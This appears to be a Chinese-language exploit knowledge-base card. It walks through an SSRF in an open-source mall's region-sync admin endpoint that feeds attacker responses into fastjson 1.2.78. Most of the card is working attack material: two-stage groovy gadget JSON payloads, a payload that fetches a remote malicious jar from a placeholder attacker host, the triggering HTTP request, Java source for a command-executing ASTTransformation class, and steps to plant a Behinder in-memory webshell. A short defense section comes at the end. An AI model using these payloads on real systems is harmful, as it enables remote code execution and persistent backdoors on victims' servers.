---
id: web-java-deser-fastjson-ssrf-response-groovy-two-stage-cache
title: 开源商城后台地区同步接口：url 拉取的响应体直入 fastjson 1.2.78，用两次 SSRF 响应完成两段式 groovy 链投毒与恶意 jar 加载 RCE
type: scenario
domain: web
path: web/java/deserialization/fastjson
technique: fastjson-ssrf-response-two-stage-groovy-cache-rce
tags:
- java
- fastjson
- ssrf
- deserialization
- groovy
- autotype
- expectclass
- cache-poisoning
- memory-shell
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1087
  verified_at: '2026-12-12T19:24:06+08:00'
  notes: 已对照原文全文与17张图核对；图01 RegionManagerController @RequestMapping manager/setting/region + @PostMapping sync，图03/05/07 Service清空数据后HttpClientUtils.doGet→initData，图09 initData首行JSONObject.parseObject，图05/13/14 URIBuilder+execute+200+EntityUtils.toString，图17/18方形JSON注入syslog触发DNS，图20 Burp Collaborator收到的DNS查询，图21两段JSON（Exception/CompilationFailedException+unit，ProcessingUnit/JavaStubCompilationUnit+CompilerConfiguration.classpathList），图22模板GrabAnnotationTransformation2构造器exec，图23 GrabAnnotationTransformation3加载groovy.grape.BehinderFilter，图24 /manager?cmd=ipconfig回显，图25冰蝎连接成功，均与卡片一致。dedup_review核对：既有web-java-deser-fastjson-1280-exception-deserializer-cache-bypass（draft）确覆盖1.2.76-1.2.82同链机制，既有SSRF响应体卡为≤1.2.68 JDBC autoDeserialize，JEECG interfaceTest先例存在；本卡新增产品入口+两次SSRF投递+内存马落地，--force理由成立。fastjson 1.2.78为原文目标组件版本，未作为affected_versions，符合规则。接口鉴权未说明已在卡内注明。无比赛名与泄漏字段
url: /docs/web/java/deserialization/fastjson/web-java-deser-fastjson-ssrf-response-groovy-two-stage-cache/
draft: false
kb_aliases:
- 商城后台反序列化
- region sync url 反序列化
- synchronizationData fastjson
- SSRF 响应体进 parseObject
- fastjson groovy 两段链
- ProcessingUnit 白名单投毒
- JavaStubCompilationUnit classpathList
- ASTTransformation 内存马
---

## 一句话结论

开源商城后台（cn.lili 包，Manager-Api 模块）的 `/manager/setting/region/sync` 接口把请求参数 `url` 直接交给 `HttpClientUtils.doGet` 发起服务端 GET，并把响应体原样传给 `JSONObject.parseObject`；攻击者把自己的 HTTP 响应作为 fastjson 输入，先发第一段 JSON 把 groovy `ProcessingUnit` 塞进反序列化器缓存，再发第二段 JSON 触发 `JavaStubCompilationUnit` 从远程 `classpathList` 加载恶意 jar，jar 内 `@GroovyASTTransformation` 类在 SPI 加载时执行代码，最终 RCE（案例回显 `ipconfig` 并植入冰蝎 Filter 内存马）。

## 原理

- **入口**：`RegionManagerController`（`@RequestMapping("/manager/setting/region")`，`@PostMapping("/sync")`，方法参数 `String url`）调用 `RegionServiceImpl.synchronizationData(url)`；服务层先清空地区数据，再：
  ```java
  String jsonString = HttpClientUtils.doGet(CharSequenceUtil.isEmpty(url) ? syncUrl : url, null);
  List<Region> regions = this.initData(jsonString);
  ```
  `HttpClientUtils.doGet` 用 `URIBuilder` 构造 URI、`httpClient.execute()` 发 GET，状态码 200 时 `EntityUtils.toString(response.getEntity(), "UTF-8")` 返回响应体——**URL 与响应体都完全由请求方控制**，等于给 fastjson 提供了一个任意可控的输入通道。
- **sink**：`initData(jsonString)` 第一行即 `JSONObject jsonObject = JSONObject.parseObject(jsonString);`。目标 classpath 中 fastjson 为 1.2.78，且项目带 groovy 依赖，满足该版本 groovy 两段链的利用条件。
- **第一段：投毒反序列化器缓存**。发送 `{"@type":"java.lang.Exception","@type":"org.codehaus.groovy.control.CompilationFailedException","unit":{}}`：第一个 `@type` 作为期望类 `Exception`，第二个是同为 Throwable 子类的 groovy 异常；其字段 `unit` 的声明类型是 `org.codehaus.groovy.control.ProcessingUnit`，fastjson 对 `{}` 值做 `TypeUtils.cast` 时调用 `ParserConfig.getDeserializer(ProcessingUnit)` 并把该类型与反序列化器写入 `deserializers` 缓存。`checkAutoType` 在黑白名单检查前先查这个缓存，于是后续请求可以“合法”引用该类型。
- **第二段：加载远程 jar**。发送 `{"@type":"org.codehaus.groovy.control.ProcessingUnit","@type":"org.codehaus.groovy.tools.javac.JavaStubCompilationUnit","config":{"@type":"org.codehaus.groovy.control.CompilerConfiguration","classpathList":["http://ATTACKER:8433/attack-1.jar"]},"gcl":null,"destDir":"/tmp"}`：`JavaStubCompilationUnit` 初始化时用 `CompilerConfiguration.classpathList` 把攻击者 jar 加入编译类路径并触发 groovy 编译；jar 内通过 `META-INF/services/org.codehaus.groovy.transform.ASTTransformation` 注册的类被 SPI 实例化，其构造函数即执行任意代码（案例在 `GrabAnnotationTransformation2` 构造器里 `Runtime.getRuntime().exec(...)`，变体 `GrabAnnotationTransformation3` 在构造器 `Class.forName("groovy.grape.BehinderFilter").newInstance()` 加载冰蝎 Filter 内存马）。
- **为什么两次请求都要打同一入口**：缓存是 JVM 级、跨请求保留的；第一段与第二段可以分别作为两个文件的 HTTP 响应，通过两次 `sync` 请求（`url` 指向不同文件）依次投递，不要求一次 JSON 内完成。
- **前置指纹**：先让 `url` 指向内容为 `{"@type":"java.net.InetSocketAddress"{"address":,"val":"<dnslog>"}}` 的文件，fastjson 宽松解析后会实例化 `InetSocketAddress` 触发 DNS 查询，用 DNSLog 即可确认响应体确实进入了 parseObject。
- **原文环境**：文章分析环境 fastjson 1.2.78、项目带 groovy 依赖；接口未提及额外鉴权（后台 Manager-Api 路由），实际可达性依部署而定。

## 触发条件

- 目标为含该地区同步接口的开源商城（cn.lili 包，Manager-Api 模块 `/manager/setting/region/sync`），且接口可被攻击者访问（案例直接传入 url 即可）。
- 目标 fastjson 版本处于 groovy 两段链适用范围（案例 1.2.78；该链一般适用于 1.2.76–1.2.82）、SafeMode 未开启，classpath 存在 groovy 依赖。
- 目标服务器能出网访问攻击者的 HTTP 服务（拉取响应体与恶意 jar）；拉取 jar 的地址与 `http://ATTACKER:8433/attack-1.jar` 类似。
- 第一段与第二段请求落到同一 JVM（缓存需要跨请求保留）。

## 利用步骤

1. 确认接口：向 `/manager/setting/region/sync` 传 `url` 指向自有 HTTP 服务，观察是否收到目标发起的 GET（SSRF 成立）。
2. 指纹验证：让响应体返回畸形 `{"@type":"java.net.InetSocketAddress"{"address":,"val":"<dnslog>"}}`，看 DNSLog 是否收到查询，确认响应体进入 fastjson parseObject。
3. 打包恶意 jar：编写实现 `ASTTransformation` 的类（如构造器执行命令或加载 Filter），注册 `META-INF/services/org.codehaus.groovy.transform.ASTTransformation`，用 `javac`/`jar` 打成 jar 托管在攻击者 HTTP 服务。
4. 第一段投毒：让 `url` 指向返回 `{"@type":"java.lang.Exception","@type":"org.codehaus.groovy.control.CompilationFailedException","unit":{}}` 的文件，触发一次 sync。
5. 第二段触发：让 `url` 指向返回 `{"@type":"org.codehaus.groovy.control.ProcessingUnit","@type":"org.codehaus.groovy.tools.javac.JavaStubCompilationUnit","config":{"@type":"org.codehaus.groovy.control.CompilerConfiguration","classpathList":["http://ATTACKER:8433/attack-1.jar"]},"gcl":null,"destDir":"/tmp"}` 的文件，再触发一次 sync；目标拉取 jar 并执行 ASTTransformation 构造器。
6. 验证与维持：命令回显确认 RCE（案例 `POST /manager?cmd=ipconfig`），或按案例将构造器改为加载自定义 Filter 实现冰蝎内存马，随后用冰蝎连接。
7. 清理：恢复地区数据、删除 /tmp 下的 jar 与编译产物。

## PoC

```text
# 第一段响应文件 1.txt（投毒 ProcessingUnit 缓存）
{"@type":"java.lang.Exception","@type":"org.codehaus.groovy.control.CompilationFailedException","unit":{}}
```

```text
# 第二段响应文件 2.txt（加载远程恶意 jar）
{"@type":"org.codehaus.groovy.control.ProcessingUnit","@type":"org.codehaus.groovy.tools.javac.JavaStubCompilationUnit","config":{"@type":"org.codehaus.groovy.control.CompilerConfiguration","classpathList":["http://ATTACKER:8433/attack-1.jar"]},"gcl":null,"destDir":"/tmp"}
```

```http
POST /manager/setting/region/sync HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

url=http://ATTACKER:8443/1.txt
# 第二次：url=http://ATTACKER:8443/2.txt
```

```java
// 恶意 jar 内类（构造器即 payload），SPI 文件：
// META-INF/services/org.codehaus.groovy.transform.ASTTransformation -> 该类全名
@GroovyASTTransformation(phase = CompilePhase.CONVERSION)
public class GrabAnnotationTransformation2 implements ASTTransformation {
    public GrabAnnotationTransformation2() {
        try { Runtime.getRuntime().exec("ipconfig"); } catch (Exception e) {}
    }
    public void visit(ASTNode[] nodes, SourceUnit source) {}
}
```

说明：第一段与第二段分别通过两次 sync 请求投递；`classpathList` 也可用数组形式；原文在目标上完成命令回显并成功用冰蝎连接内存马。

## 变体与关联

- **投递通道变体**：任何“拉取 URL 响应体 → fastjson 解析”的接口都可作为入口（回调校验、预览、数据同步），本卡入口为地区同步；若接口有域名白名单，可结合自有域名/开放重定向/DNS 重绑定。
- **链变体**：本卡第二段用 groovy `JavaStubCompilationUnit`；同类两段式缓存还可接 Jackson/commons-io 读写文件或 JDBC 链，取决于 classpath 依赖。
- **落地形态变体**：ASTTransformation 构造器可执行命令、写文件、或 `Class.forName` 加载自定义 Filter 注册为冰蝎/哥斯拉内存马（案例 GrabAnnotationTransformation3 → groovy.grape.BehinderFilter）；内存马无文件落地，重启前持续可用。
- **关联**：`[[web-java-deser-fastjson-1280-exception-deserializer-cache-bypass]]`（两段式缓存机制与 groovy/Jackson 链的通用版，本卡是其“SSRF 响应投递 + 商城后台入口 + 内存马落地”的产品化案例）；`[[web-java-deser-fastjson-ssrf-callback-body-parse-jdbc-rce]]`（同为 SSRF 响应体进 fastjson，落地链为 JDBC autoDeserialize）；`[[web-java-deser-fastjson-mysql-jdbc-autodeserialize]]`（JDBC 链细节）。
- **边界**：SafeMode/固定 DTO/Jackson 替代、接口鉴权或域名白名单、目标不能出网、fastjson 升级或 groovy 依赖移除时链断。

## 检测与防御

- **修复**：不要把远端响应体交给 `parseObject`；改用固定 DTO（`JSON.parseObject(body, RegionDTO.class)` 仍需 autoType 关闭/safeMode，最好用 Jackson 绑定固定类型并忽略未知字段）；`url` 参数做协议+域名白名单并禁用内网地址；升级 fastjson 并开启 SafeMode；移除不必要的 groovy 依赖。
- **加固**：`RegionManagerController` 等后台接口加认证与来源限制；出站请求走代理并做白名单；JVM 侧限制 groovy 编译与远程 classpath。
- **检测**：`/manager/setting/region/sync` 的 `url` 指向陌生地址；服务器向外部拉取 `.txt`/`.jar`；响应体内容含 `@type`、`ProcessingUnit`、`JavaStubCompilationUnit`、`classpathList`；JVM 出现 groovy 编译与 SPI 加载；随后 `/manager?cmd=` 类请求或 Filter 注册迹象（内存马）。
